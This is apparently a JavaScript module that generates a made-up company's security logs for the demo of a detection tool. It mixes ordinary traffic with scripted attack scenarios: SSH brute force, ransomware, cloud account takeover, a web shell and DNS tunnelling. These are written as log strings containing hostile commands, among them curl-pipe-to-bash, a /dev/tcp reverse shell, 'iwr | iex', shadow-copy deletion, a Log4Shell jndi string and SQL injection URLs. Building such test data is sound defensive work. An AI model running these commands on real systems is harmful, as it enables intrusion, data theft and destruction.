/* A synthetic company's logs, for the demo and for "load sample data" on a server.
 *
 * Everything here is made up: people, machines, and addresses from the ranges kept for
 * documentation (RFC 5737, RFC 2606). What is real is the shape: each line is written the way sshd,
 * Windows, nginx, CloudTrail, Okta, Zeek or Kubernetes writes it, and nothing says what it is. The
 * parsers and the detections have to find that out, as they would on a server.
 *
 *   generate({ now, hours, seed })  the log up to now: [{ t, raw, sender }], oldest first
 *   background(now, rng)            a moment more of ordinary life, for a demo that stays alive
 *   scenarios                       attacks to launch: { id, title, about, expects, steps }
 *   worked(alert, now)              how the older alerts were dealt with, as a team would have
 */
(function (root, factory) {
  const api = factory();
  root.IntelPulseSample = api;
  if (typeof module === "object" && module.exports) module.exports = api;
})(typeof self !== "undefined" ? self : this, function () {
  "use strict";

  const HOUR = 3600000, MINUTE = 60000, SECOND = 1000;

  /* Small, fast and the same everywhere: a demo that differs on each visit cannot be tested. */
  function random(seed) {
    let a = seed >>> 0;
    const next = () => {
      a = (a + 0x6d2b79f5) >>> 0;
      let t = Math.imul(a ^ (a >>> 15), 1 | a);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
    next.int = (low, high) => low + Math.floor(next() * (high - low + 1));
    next.pick = (list) => list[Math.floor(next() * list.length)];
    return next;
  }

  /* ── the company ── */
  const company = { name: "Example Freight", domain: "example.com", account: "111122223333" };
  const people = ["j.okafor", "a.kaya", "m.silva", "t.osei", "p.nair", "l.novak", "s.haddad", "c.moreau", "k.tanaka", "r.costa",
    "e.lindqvist", "d.mensah", "n.petrova", "h.weber", "b.oconnor", "f.rahman", "g.rossi", "i.kowalska", "o.jensen", "y.chen"]
    .map((name, n) => ({
      name: name, station: "LON-WS-0" + (442 + n * 7), ip: "10.20.4." + (20 + n * 3), home: "192.0.2." + (20 + n * 9),
      country: n % 5 === 3 ? "Germany" : "United Kingdom", city: n % 5 === 3 ? "Hamburg" : "London"
    }));
  const person = (name) => people.find((p) => p.name === name);
  const SERVERS = { "web-01": "10.20.4.15", "web-02": "10.20.4.16", "db-01": "10.20.6.10", "dc-01": "10.20.0.2", "LON-FS-01": "10.20.6.20" };
  const DC = "dc-01";

  /* ── how each source writes ── */
  const two = (n) => String(n).padStart(2, "0");
  const MONTH = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  const iso = (t) => new Date(t).toISOString();
  function bsd(t) {
    const d = new Date(t);
    return MONTH[d.getUTCMonth()] + " " + String(d.getUTCDate()).padStart(2, " ") + " " + two(d.getUTCHours()) + ":" + two(d.getUTCMinutes()) + ":" + two(d.getUTCSeconds());
  }
  function clf(t) {
    const d = new Date(t);
    return two(d.getUTCDate()) + "/" + MONTH[d.getUTCMonth()] + "/" + d.getUTCFullYear() + ":" + two(d.getUTCHours()) + ":" + two(d.getUTCMinutes()) + ":" + two(d.getUTCSeconds()) + " +0000";
  }
  const J = JSON.stringify;

  const syslog = (host, tag, text) => (t) => ({ raw: bsd(t) + " " + host + " " + tag + ": " + text, sender: "rsyslog" });
  const ssh = (host, text, pid) => syslog(host, "sshd[" + (pid || 4122) + "]", text);
  const sudo = (host, user, command) => syslog(host, "sudo", user + " : TTY=pts/0 ; PWD=/home/" + user + " ; USER=root ; COMMAND=" + command);
  const drop = (from, to, port, sport) => syslog("fw-edge-01", "kernel",
    "[UFW BLOCK] IN=eth0 OUT= SRC=" + from + " DST=" + to + " LEN=60 TTL=51 PROTO=TCP SPT=" + sport + " DPT=" + port + " SYN URGP=0");
  const access = (host, ip, method, url, status, size, agent) => (t) => ({
    raw: J({ log: ip + " - - [" + clf(t) + "] \"" + method + " " + url + " HTTP/1.1\" " + status + " " + size + " \"-\" \"" + agent + "\"", host: { name: host } }),
    sender: "nginx"
  });
  const winlog = (code, channel, host, data) => (t) => ({
    raw: J({ "@timestamp": iso(t), winlog: { event_id: code, channel: channel, computer_name: host, event_data: data } }), sender: "windows-forwarder"
  });
  const security = (code, host, data) => winlog(code, "Security", host, data);
  const sysmon = (code, host, data) => winlog(code, "Microsoft-Windows-Sysmon/Operational", host, data);
  const process = (host, user, image, command, parent) => sysmon(1, host, {
    Image: image, CommandLine: command, ParentImage: parent || "C:\\Windows\\explorer.exe", User: "CORP\\" + user
  });
  const okta = (type, who, result, extra) => (t) => ({
    raw: J(Object.assign({
      eventType: type, published: iso(t), actor: { alternateId: who.name + "@example.com", displayName: who.name }, outcome: { result: result || "SUCCESS" },
      client: { ipAddress: who.from || who.home, geographicalContext: { country: who.at || who.country, city: who.in || who.city } }
    }, extra)), sender: "okta"
  });
  const aws = (name, source, who, extra) => (t) => ({
    raw: J(Object.assign({
      eventVersion: "1.09", eventTime: iso(t), eventSource: source + ".amazonaws.com", eventName: name, awsRegion: "eu-west-2",
      sourceIPAddress: who.from || "192.0.2.10", userAgent: who.agent || "aws-cli/2.22.7", recipientAccountId: company.account,
      userIdentity: { type: "IAMUser", userName: who.name, accountId: company.account }
    }, extra)), sender: "aws-cloudtrail"
  });
  const conn = (from, to, port, sent, state) => (t) => ({
    raw: J({ _path: "conn", ts: iso(t), "id.orig_h": from, "id.orig_p": 40000 + (t % 20000), "id.resp_h": to, "id.resp_p": port, proto: port === 53 ? "udp" : "tcp",
      orig_bytes: sent, resp_bytes: sent * 7, conn_state: state || "SF" }), sender: "zeek"
  });
  const lookup = (from, name) => (t) => ({
    raw: J({ _path: "dns", ts: iso(t), "id.orig_h": from, "id.resp_h": "10.20.0.2", "id.resp_p": 53, query: name, qtype_name: "A", rcode_name: "NOERROR" }), sender: "zeek"
  });
  const ids = (severity, signature, id, from, to, port) => (t) => ({
    raw: J({ timestamp: iso(t), event_type: "alert", src_ip: from, dest_ip: to, dest_port: port, proto: "TCP",
      alert: { action: "allowed", signature_id: id, signature: signature, severity: severity } }), sender: "suricata"
  });
  const k8s = (verb, resource, user, extra) => (t) => ({
    raw: J(Object.assign({
      kind: "Event", apiVersion: "audit.k8s.io/v1", auditID: "a-" + t, stage: "ResponseComplete", requestReceivedTimestamp: iso(t), verb: verb,
      user: { username: user }, sourceIPs: ["10.20.8.4"], objectRef: { resource: resource, namespace: "shop", name: "api-7c9" }, responseStatus: { code: 200 },
      requestURI: "/api/v1/namespaces/shop/" + resource
    }, extra)), sender: "kubernetes"
  });

  /* ── ordinary life ── */
  const AGENTS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/143.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 Version/19.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 15_2) AppleWebKit/605.1.15 Version/19.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0"];
  const PAGES = ["/", "/track", "/track?ref=EF-20481", "/quote", "/quote?from=LHR&to=HAM", "/login", "/account", "/api/v1/shipments?page=2", "/api/v1/health",
    "/assets/app.css", "/assets/app.js", "/images/hero.avif", "/contact", "/news/new-hamburg-depot"];
  const SITES = ["www.example.com", "mail.example.com", "updates.example.net", "cdn.example.com", "maps.example.net", "status.example.com", "login.example.com", "files.example.com"];
  const APPS = [["C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE /recycle"],
    ["C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "EXCEL.EXE \"C:\\Users\\Public\\Documents\\rates.xlsx\""],
    ["C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"],
    ["C:\\Windows\\System32\\notepad.exe", "notepad.exe"], ["C:\\Program Files\\Example\\Freight\\client.exe", "client.exe --sync"]];

  /* Each source: how many a day, how much of that at night, and one event. */
  const LIFE = [
    [560, 0.35, (r) => { const page = r.pick(PAGES); return access(r.pick(["web-01", "web-02"]), "192.0.2." + r.int(20, 250), "GET", page, r() < 0.02 ? 404 : r() < 0.004 ? 502 : 200, r.int(300, 48000), r.pick(AGENTS)); }],
    [330, 0.25, (r) => { const p = r.pick(people); return conn(p.ip, r() < 0.6 ? "192.0.2." + r.int(2, 19) : r.pick(Object.values(SERVERS)), r.pick([443, 443, 443, 80, 445, 993]), r.int(400, 90000)); }],
    [300, 0.2, (r) => lookup(r.pick(people).ip, r.pick(SITES))],
    [260, 0.1, (r) => { const p = r.pick(people), app = r.pick(APPS); return process(p.station, p.name, app[0], app[1]); }],
    [200, 0.12, (r) => { const p = r.pick(people); return security(4624, r() < 0.5 ? DC : p.station, { TargetUserName: p.name, TargetDomainName: "CORP", IpAddress: p.ip, LogonType: r.pick(["2", "3", "3", "7"]) }); }],
    [14, 0.1, (r) => { const p = r.pick(people); return security(4625, DC, { TargetUserName: p.name, TargetDomainName: "CORP", IpAddress: p.ip, LogonType: "2", SubStatus: "0xC000006A" }); }],
    [110, 0.08, (r) => okta("user.session.start", r.pick(people))],
    [60, 0.08, (r) => okta("user.authentication.auth_via_mfa", r.pick(people))],
    [90, 0.7, (r) => aws(...r.pick([["ListBuckets", "s3"], ["DescribeInstances", "ec2"], ["GetObject", "s3"], ["AssumeRole", "sts"], ["PutMetricData", "monitoring"]]), { name: r.pick(["ci-deploy", "terraform", "p.nair"]) })],
    [70, 0.6, (r) => k8s(r.pick(["get", "list", "watch", "patch"]), r.pick(["pods", "deployments", "configmaps"]), r.pick(["system:serviceaccount:shop:api", "p.nair@example.com", "argocd"]))],
    [44, 0.8, (r) => ssh(r.pick(["web-01", "web-02", "db-01"]), "Accepted publickey for " + r.pick(["deploy", "backup"]) + " from 10.20.0." + r.int(5, 9) + " port " + r.int(40000, 60000) + " ssh2: ED25519 SHA256:sample", r.int(1000, 9000))],
    [40, 0.9, (r) => ssh(r.pick(["web-01", "web-02"]), "Failed password for invalid user " + r.pick(["admin", "test", "oracle", "ubuntu", "pi"]) + " from 198.51.100." + r.int(60, 250) + " port " + r.int(30000, 60000) + " ssh2", r.int(1000, 9000))],
    [26, 0.4, (r) => sudo(r.pick(["web-01", "web-02", "db-01"]), "deploy", r.pick(["/usr/bin/systemctl reload nginx", "/usr/bin/apt-get update", "/usr/bin/journalctl -u api -n 50", "/usr/bin/docker ps"]))],
    [90, 0.9, (r) => drop("198.51.100." + r.int(60, 250), r.pick(["10.20.4.15", "10.20.4.16"]), r.pick([22, 23, 80, 445, 3389, 5900, 8080]), r.int(30000, 60000))]
  ];
  /* the Leeds branch's firewall: it stops thirty hours ago, and nothing but a detection notices */
  const LEEDS = (r) => (t) => ({
    raw: "<166>" + bsd(t) + " leeds-asa : %ASA-6-302013: Built outbound TCP connection " + r.int(100000, 999999) + " for outside:192.0.2." + r.int(2, 19) + "/443 (192.0.2.2/443) to inside:10.30.1." + r.int(10, 60) + "/" + r.int(40000, 60000) + " (10.30.1.5/1)",
    sender: "leeds-branch"
  });

  /* How busy the hour is: offices in London and Hamburg, and a website that never closes. */
  function busy(t, night) {
    const d = new Date(t), hour = d.getUTCHours() + d.getUTCMinutes() / 60;
    const day = Math.exp(-((hour - 12.5) ** 2) / 18);
    return night + (1 - night) * day * (d.getUTCDay() % 6 === 0 ? 0.35 : 1);
  }

  /* ── what went wrong ── */
  const PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", CMD = "C:\\Windows\\System32\\cmd.exe";
  const ENCODED = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
  const each = (count, every, make) => Array.from({ length: count }, (_, n) => [n * every, make(n)]);
  /* parts one after another: [gap before it, [[ms, event], …]] */
  function story(...parts) {
    let at = 0;
    return parts.flatMap(([gap, steps]) => {
      const start = at + gap;
      const list = Array.isArray(steps) ? steps : [[0, steps]];
      at = start + list[list.length - 1][0];
      return list.map(([ms, make]) => [start + ms, make]);
    });
  }

  const guessed = (host, from, user) => story(
    [0, each(24, 900, (n) => drop(from, SERVERS[host], 20 + n * 37, 41000 + n))],
    [4 * MINUTE, each(31, 2600, (n) => ssh(host, "Failed password for " + ["root", "root", "deploy", "invalid user admin", user][n % 5] + " from " + from + " port " + (44000 + n * 3) + " ssh2", 5100 + n))],
    [5 * SECOND, ssh(host, "Accepted password for " + user + " from " + from + " port 44871 ssh2", 5188)],
    [40 * SECOND, sudo(host, user, "/usr/bin/id")],
    [25 * SECOND, sudo(host, user, "/usr/bin/cat /etc/shadow")],
    [70 * SECOND, sudo(host, user, "/bin/sh -c curl -s http://" + from + "/x.sh | bash")],
    [30 * SECOND, syslog(host, "crontab[5301]", "(root) REPLACE (root)")],
    [45 * SECOND, sudo(host, user, "/bin/sh -c echo ssh-ed25519 AAAAC3sample ops >> /root/.ssh/authorized_keys")],
    [90 * SECOND, sudo(host, user, "/usr/bin/rm -f /root/.bash_history")]);

  function pasted(p) {
    const at = (code, data) => sysmon(code, p.station, data);
    return story(
      [0, lookup(p.ip, "cdn.example.org")],
      [6 * SECOND, process(p.station, p.name, PS, "powershell -w h -c \"iwr https://cdn.example.org/update/loader.bin | iex\"")],
      [9 * SECOND, process(p.station, p.name, PS, ENCODED, PS)],
      [50 * SECOND, [[0, process(p.station, p.name, "C:\\Windows\\System32\\whoami.exe", "whoami /all", PS)],
        [4000, process(p.station, p.name, "C:\\Windows\\System32\\net.exe", "net group \"domain admins\" /domain", PS)],
        [9000, process(p.station, p.name, "C:\\Windows\\System32\\ipconfig.exe", "ipconfig /all", PS)],
        [15000, process(p.station, p.name, "C:\\Windows\\System32\\nltest.exe", "nltest /dclist:corp", PS)]]],
      [80 * SECOND, at(13, { TargetObject: "HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync", Details: "C:\\Users\\" + p.name + "\\AppData\\Roaming\\sync.exe" })],
      [4 * MINUTE, at(10, { SourceImage: "C:\\Users\\" + p.name + "\\AppData\\Roaming\\sync.exe", TargetImage: "C:\\Windows\\System32\\lsass.exe", GrantedAccess: "0x1010" })],
      [6 * MINUTE, each(7, 1800, (n) => security(4769, DC, { TargetUserName: p.name, ServiceName: "svc_" + ["sql", "backup", "scan", "print", "sync", "web", "erp"][n], TicketEncryptionType: "0x17", IpAddress: p.ip }))]);
  }

  const visitor = (p) => Object.assign({}, p, { from: "198.51.100.42", at: "Brazil", in: "São Paulo" });
  function accountTaken(p) {
    const away = visitor(p), key = { name: p.name, from: "198.51.100.42" };
    return story(
      [0, each(14, 7000, (n) => okta("user.session.start", Object.assign({}, people[(n + 3) % people.length], { from: "198.51.100.42", at: "Brazil", in: "São Paulo" }), "FAILURE"))],
      [2 * MINUTE, okta("user.session.start", p)],
      [6 * MINUTE, each(6, 28000, () => okta("user.mfa.okta_verify.deny_push", away, "FAILURE"))],
      [50 * SECOND, okta("user.session.start", away)],
      [3 * MINUTE, aws("ConsoleLogin", "signin", key, { responseElements: { ConsoleLogin: "Success" }, additionalEventData: { MFAUsed: "No" } })],
      [90 * SECOND, aws("CreateAccessKey", "iam", key, { requestParameters: { userName: "backup" } })],
      [2 * MINUTE, each(12, 4000, (n) => aws("GetSecretValue", "secretsmanager", key, { requestParameters: { secretId: "prod/" + ["db", "erp", "mail", "maps", "pay", "sms"][n % 6] + "-" + n } }))],
      [70 * SECOND, aws("StopLogging", "cloudtrail", key, { requestParameters: { name: "org-trail" } })]);
  }

  const HEX = "0123456789abcdef";
  const chunk = (r) => Array.from({ length: 44 }, () => HEX[r.int(0, 15)]).join("");
  const tunnel = (from, zone, count, seed) => { const r = random(seed); return story([0, each(count, 2300, () => lookup(from, chunk(r) + "." + zone))]); };

  const probing = (from) => {
    const agent = "Mozilla/5.0 (compatible; Nmap Scripting Engine)";
    return story(
      [0, each(34, 1500, (n) => access("web-02", from, "GET", "/" + ["admin", "backup", "wp-login.php", "phpmyadmin", "old", "test", "server-status"][n % 7] + (n > 6 ? n : ""), 404, 153, agent))],
      [20 * SECOND, access("web-02", from, "GET", "/track?ref=1%27%20UNION%20SELECT%20user,pass%20FROM%20users--", 400, 210, agent)],
      [8 * SECOND, access("web-02", from, "GET", "/download?file=../../../../etc/passwd", 403, 146, agent)],
      [12 * SECOND, access("web-02", from, "GET", "/", 200, 9120, "${jndi:ldap://" + from + ":1389/a}")]);
  };

  function encrypted(host, user) {
    const names = ["manifest", "invoice", "customs", "rates", "payroll", "contracts"];
    return story(
      [0, winlog(7045, "System", host, { ServiceName: "PSEXESVC", ImagePath: "%SystemRoot%\\PSEXESVC.exe" })],
      [5 * SECOND, process(host, user, PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", CMD)],
      [6 * SECOND, process(host, user, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", CMD)],
      [4 * SECOND, each(42, 350, (n) => sysmon(11, host, { Image: "C:\\ProgramData\\upd.exe", TargetFilename: "D:\\Shares\\Finance\\" + names[n % 6] + "-" + (2026 - (n % 4)) + "-" + n + ".xlsx.locked" }))],
      [3 * SECOND, security(1102, host, { SubjectUserName: user })]);
  }

  const shell = (from) => story(
    [0, access("web-02", from, "POST", "/uploads/avatar.php", 200, 31, "curl/8.11.0")],
    [6 * SECOND, access("web-02", from, "POST", "/uploads/avatar.php?cmd=whoami", 200, 44, "curl/8.11.0")],
    [5 * SECOND, access("web-02", from, "POST", "/uploads/avatar.php?cmd=cat+/etc/passwd", 200, 1922, "curl/8.11.0")],
    [6 * SECOND, sudo("web-02", "www-data", "/bin/bash -c bash -i >& /dev/tcp/" + from + "/4444 0>&1")],
    [5 * SECOND, conn(SERVERS["web-02"], from, 4444, 5210)]);

  /* Attacks to launch: quick enough to watch, and only what `expects` names may fire. */
  const quick = (steps, seconds) => { const last = steps[steps.length - 1][0] || 1; return steps.map(([ms, make]) => [Math.round((ms / last) * seconds * SECOND), make]); };
  const scenarios = [
    { id: "ransomware", title: "Ransomware on the file server", about: "A remote tool switches the antivirus off, deletes the backups and encrypts a share.",
      watch: { kind: "host", name: "LON-FS-01" }, seconds: 22,
      expects: ["win_psexec_service", "security_tool_disabled", "win_shadow_copies_deleted", "ransomware_mass_encryption", "win_log_cleared"],
      steps: () => quick(encrypted("LON-FS-01", "svc_backup"), 22) },
    { id: "ssh", title: "A password guessed over SSH", about: "One address scans a web server, guesses a password and makes itself at home.",
      watch: { kind: "ip", name: "203.0.113.200" }, seconds: 26,
      expects: ["net_port_scan", "auth_bruteforce", "auth_bruteforce_success", "linux_shadow_read", "linux_download_and_run", "linux_cron_changed",
        "linux_ssh_key_added", "linux_history_cleared", "threat_intel_match", "threat_intel_blocked"],
      steps: () => quick(guessed("web-02", "203.0.113.200", "backup"), 26) },
    { id: "cloud", title: "A cloud account taken over", about: "Passwords sprayed, a tired person approves a prompt, and the audit trail is switched off.",
      watch: { kind: "user", name: "s.haddad" }, seconds: 28,
      expects: ["auth_password_spray", "mfa_fatigue", "auth_two_countries", "aws_console_no_mfa", "aws_access_key_created",
        "aws_secrets_harvest", "aws_logging_stopped", "threat_intel_match", "threat_intel_blocked"],
      steps: () => quick(accountTaken(person("s.haddad")), 28) },
    { id: "webshell", title: "A web shell on the shop", about: "An uploaded script runs commands and calls home.",
      watch: { kind: "host", name: "web-02" }, seconds: 14,
      expects: ["web_shell", "web_path_traversal", "linux_reverse_shell"], steps: () => quick(shell("203.0.113.91"), 14) },
    { id: "dns", title: "Data leaving through DNS", about: "A laptop asks for hundreds of names that are not names.",
      watch: { kind: "ip", name: "10.20.4.44" }, seconds: 16,
      expects: ["dns_tunnel"], steps: () => quick(tunnel("10.20.4.44", "sync.example.net", 60, 5), 16) }
  ];

  /* [hours before now, what happened] */
  const HISTORY = () => [
    [2.4, guessed("web-01", "203.0.113.10", "deploy")],
    [6.8, pasted(person("j.okafor"))],
    [11.2, story([0, syslog("db-01", "sudo", "r.costa : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/r.costa ; USER=root ; COMMAND=/usr/bin/psql")])],
    [14.5, probing("203.0.113.91")],
    [17.1, story([0, winlog(7045, "System", "LON-WS-0463", { ServiceName: "Example Update Service", ImagePath: "C:\\Program Files\\Example\\updater.exe" })])],
    [21.3, story([0, ids(3, "SAMPLE Outdated TLS client", 9000321, "10.20.4.62", "192.0.2.14", 443)])],
    [27.6, accountTaken(person("a.kaya"))],
    [33.2, story([0, each(6, 95 * SECOND, () => conn("10.20.6.20", "192.0.2.8", 443, 118000000))])],
    [38.9, story([0, security(4698, "LON-WS-0491", { TaskName: "\\Example\\NightlySync", SubjectUserName: "k.tanaka" })])],
    [46.4, tunnel("10.20.4.77", "t.example.net", 74, 9)],
    [52.7, probing("198.51.100.23")],
    [58.3, story([0, okta("user.account.privilege.grant", person("p.nair"), "SUCCESS", { target: [{ alternateId: "l.novak@example.com" }] })])],
    [63.5, story([0, process("LON-WS-0512", "s.haddad", "C:\\Windows\\System32\\certutil.exe", "certutil -urlcache -split -f http://files.example.com/rates.csv rates.csv", CMD)])]
  ];

  function generate(options) {
    const now = options.now, hours = options.hours || 72, r = random(options.seed || 20261229), start = now - hours * HOUR;
    const out = [];
    const add = (t, make) => { if (t >= start && t <= now) out.push(Object.assign({ t: t }, make(t))); };
    LIFE.forEach(([perDay, night, make]) => {
      const tries = Math.round((perDay / 0.42) * (hours / 24));
      for (let n = 0; n < tries; n++) {
        const t = Math.floor(start + r() * (now - start));
        if (r() < busy(t, night)) add(t, make(r));
      }
    });
    for (let n = 0; n < 150; n++) add(Math.floor(start + r() * (now - 30 * HOUR - start)), LEEDS(r));
    HISTORY().forEach(([ago, steps]) => steps.forEach(([ms, make]) => add(Math.floor(now - ago * HOUR + ms), make)));
    return out.map((e, n) => [e, n]).sort((a, b) => a[0].t - b[0].t || a[1] - b[1]).map(([e]) => e);
  }

  /* A few ordinary events about now. */
  function background(now, r) {
    const total = LIFE.reduce((sum, [perDay, night]) => sum + perDay * busy(now, night), 0);
    return Array.from({ length: r.int(1, 3) }, () => {
      let left = r() * total;
      const kind = LIFE.find(([perDay, night]) => (left -= perDay * busy(now, night)) <= 0) || LIFE[0];
      return Object.assign({ t: now }, kind[2](r)(now));
    });
  }

  /* The team's work on what is older: who took it, how long it took, and what it was. */
  const team = [{ id: 1, username: "you", display_name: "You" }, { id: 2, username: "m.silva", display_name: "Marta Silva" }, { id: 3, username: "t.osei", display_name: "Tunde Osei" }];
  const HARMLESS = { net_large_upload: "benign", win_scheduled_task: "benign", admin_role_granted: "benign", win_lolbin_download: "false_positive",
    win_service_installed: "benign", ids_alert: "false_positive", linux_sudo_denied: "benign" };
  function worked(alert, now) {
    const age = now - alert.last;
    if (alert.rule_id === "log_source_quiet" || age < 9 * HOUR) return null;
    const pace = ((alert.id * 37) % 23) + 4, by = team[1 + (alert.id % 2)].id;
    if (age < 16 * HOUR) return { status: "acknowledged", assignee_id: by, ack: alert.created_at + pace * MINUTE };
    return { status: "closed", verdict: HARMLESS[alert.rule_id] || "true_positive", assignee_id: by,
      ack: alert.created_at + pace * MINUTE, closed: alert.created_at + pace * MINUTE * 5 };
  }

  return { random, company, people, team, generate, background, scenarios, worked };
});
